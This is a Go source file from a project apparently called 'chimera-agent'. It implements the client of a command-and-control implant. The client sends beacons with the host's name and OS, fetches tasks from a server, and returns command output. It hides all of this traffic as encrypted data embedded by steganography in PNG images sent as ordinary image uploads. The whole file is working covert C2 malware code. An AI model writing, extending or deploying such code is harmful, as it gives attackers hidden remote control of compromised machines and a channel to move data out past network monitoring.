package client

import (
	"bytes"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	"io"
	"log"
	"net/http"
	"os"
	"time"

	agentcrypto "chimera-agent/crypto"
	"chimera-agent/stego"
)

type Config struct {
	ServerURL string
	AgentID   string
	Key       []byte
	KeyPrev   []byte

	BeaconSleep time.Duration
	HTTPClient  *http.Client
	CACert      string
	Cert        string
	KeyFile     string
}

type Client struct {
	cfg     Config
	carrier *image.NRGBA
}

func New(cfg Config) *Client {
	if cfg.HTTPClient == nil {
		transport := &http.Transport{
			Proxy:                 http.ProxyFromEnvironment,
			ForceAttemptHTTP2:     true,
			MaxIdleConns:          100,
			IdleConnTimeout:       90 * time.Second,
			TLSHandshakeTimeout:   10 * time.Second,
			ExpectContinueTimeout: 1 * time.Second,
		}

		if cfg.CACert != "" {
			caCert, err := os.ReadFile(cfg.CACert)
			if err != nil {
				log.Printf("WARNING: Failed to read CA cert: %v", err)
			} else {
				caCertPool := x509.NewCertPool()
				caCertPool.AppendCertsFromPEM(caCert)

				tlsConfig := &tls.Config{
					RootCAs: caCertPool,
				}

				if cfg.Cert != "" && cfg.KeyFile != "" {
					cert, err := tls.LoadX509KeyPair(cfg.Cert, cfg.KeyFile)
					if err != nil {
						log.Printf("WARNING: Failed to load client keypair: %v", err)
					} else {
						tlsConfig.Certificates = []tls.Certificate{cert}
						log.Println("[*] mTLS enabled")
					}
				}

				transport.TLSClientConfig = tlsConfig
			}
		}

		cfg.HTTPClient = &http.Client{
			Timeout:   30 * time.Second,
			Transport: transport,
		}
	}
	c := &Client{cfg: cfg}
	c.carrier = generateCarrier()
	return c
}

type envelope struct {
	Version     int            `json:"v"`
	Type        string         `json:"type"`
	TimestampMs int64          `json:"ts"`
	Nonce       string         `json:"nonce"`
	Payload     map[string]any `json:"payload"`
}

func newEnvelope(msgType string, payload map[string]any) *envelope {
	nonce := make([]byte, 16)
	rand.Read(nonce)
	return &envelope{
		Version:     1,
		Type:        msgType,
		TimestampMs: time.Now().UnixMilli(),
		Nonce:       hex.EncodeToString(nonce),
		Payload:     payload,
	}
}

func (e *envelope) toBytes() []byte {
	data, _ := json.Marshal(e)
	return data
}

func parseTaskEnvelope(data []byte) (*Task, error) {
	var raw map[string]json.RawMessage
	if err := json.Unmarshal(data, &raw); err != nil {
		var task Task
		if err2 := json.Unmarshal(data, &task); err2 != nil {
			return nil, fmt.Errorf("parse task: %w", err2)
		}
		return &task, nil
	}

	if _, hasVersion := raw["v"]; hasVersion {
		var env envelope
		if err := json.Unmarshal(data, &env); err != nil {
			return nil, fmt.Errorf("parse envelope: %w", err)
		}
		payloadBytes, err := json.Marshal(env.Payload)
		if err != nil {
			return nil, fmt.Errorf("marshal payload: %w", err)
		}
		var task Task
		if err := json.Unmarshal(payloadBytes, &task); err != nil {
			return nil, fmt.Errorf("parse task payload: %w", err)
		}
		return &task, nil
	}

	var task Task
	if err := json.Unmarshal(data, &task); err != nil {
		return nil, fmt.Errorf("parse legacy task: %w", err)
	}
	return &task, nil
}

func (c *Client) Beacon(hostname, osInfo string) error {
	env := newEnvelope("beacon", map[string]any{
		"id":       c.cfg.AgentID,
		"hostname": hostname,
		"os":       osInfo,
	})

	encrypted, err := agentcrypto.Encrypt(env.toBytes(), c.cfg.Key)
	if err != nil {
		return fmt.Errorf("beacon encrypt: %w", err)
	}

	stegoImg, err := stego.Embed(c.getCarrier(), encrypted)
	if err != nil {
		return fmt.Errorf("beacon embed: %w", err)
	}

	var buf bytes.Buffer
	if err := stego.EncodePNG(&buf, stegoImg); err != nil {
		return fmt.Errorf("beacon encode png: %w", err)
	}

	resp, err := c.cfg.HTTPClient.Post(
		c.cfg.ServerURL+"/beacon",
		"image/png",
		&buf,
	)
	if err != nil {
		return fmt.Errorf("beacon request: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		return fmt.Errorf("beacon: server returned %d: %s", resp.StatusCode, body)
	}
	return nil
}

type Task struct {
	CmdID   int    `json:"cmd_id"`
	Command string `json:"command"`
}

func (c *Client) FetchTask() (*Task, error) {
	resp, err := c.cfg.HTTPClient.Get(
		c.cfg.ServerURL + "/task/" + c.cfg.AgentID,
	)
	if err != nil {
		return nil, fmt.Errorf("fetch task: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode == http.StatusNoContent {
		return nil, nil
	}
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("fetch task: status %d", resp.StatusCode)
	}

	img, err := stego.DecodePNG(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("fetch task decode png: %w", err)
	}

	encrypted, err := stego.Extract(img)
	if err != nil {
		return nil, fmt.Errorf("fetch task extract: %w", err)
	}

	decrypted, err := agentcrypto.Decrypt(encrypted, c.cfg.Key, c.cfg.KeyPrev)
	if err != nil {
		return nil, fmt.Errorf("fetch task decrypt: %w", err)
	}

	return parseTaskEnvelope(decrypted)
}

func (c *Client) SendResult(cmdID int, output string) error {
	env := newEnvelope("result", map[string]any{
		"cmd_id": cmdID,
		"output": output,
	})

	encrypted, err := agentcrypto.Encrypt(env.toBytes(), c.cfg.Key)
	if err != nil {
		return fmt.Errorf("result encrypt: %w", err)
	}

	stegoImg, err := stego.Embed(c.getCarrier(), encrypted)
	if err != nil {
		return fmt.Errorf("result embed: %w", err)
	}

	var buf bytes.Buffer
	if err := stego.EncodePNG(&buf, stegoImg); err != nil {
		return fmt.Errorf("result encode png: %w", err)
	}

	resp, err := c.cfg.HTTPClient.Post(
		c.cfg.ServerURL+"/result/"+c.cfg.AgentID,
		"image/png",
		&buf,
	)
	if err != nil {
		return fmt.Errorf("result request: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		return fmt.Errorf("result: server returned %d: %s", resp.StatusCode, body)
	}
	return nil
}

func (c *Client) getCarrier() *image.NRGBA {
	bounds := c.carrier.Bounds()
	cp := image.NewNRGBA(bounds)
	copy(cp.Pix, c.carrier.Pix)
	return cp
}

func generateCarrier() *image.NRGBA {
	const size = 512
	img := image.NewNRGBA(image.Rect(0, 0, size, size))
	for y := 0; y < size; y++ {
		for x := 0; x < size; x++ {
			img.SetNRGBA(x, y, color.NRGBA{
				R: uint8((x + y) % 256),
				G: uint8((x*2 + y) % 256),
				B: uint8((y*2 + x) % 256),
				A: 255,
			})
		}
	}
	return img
}
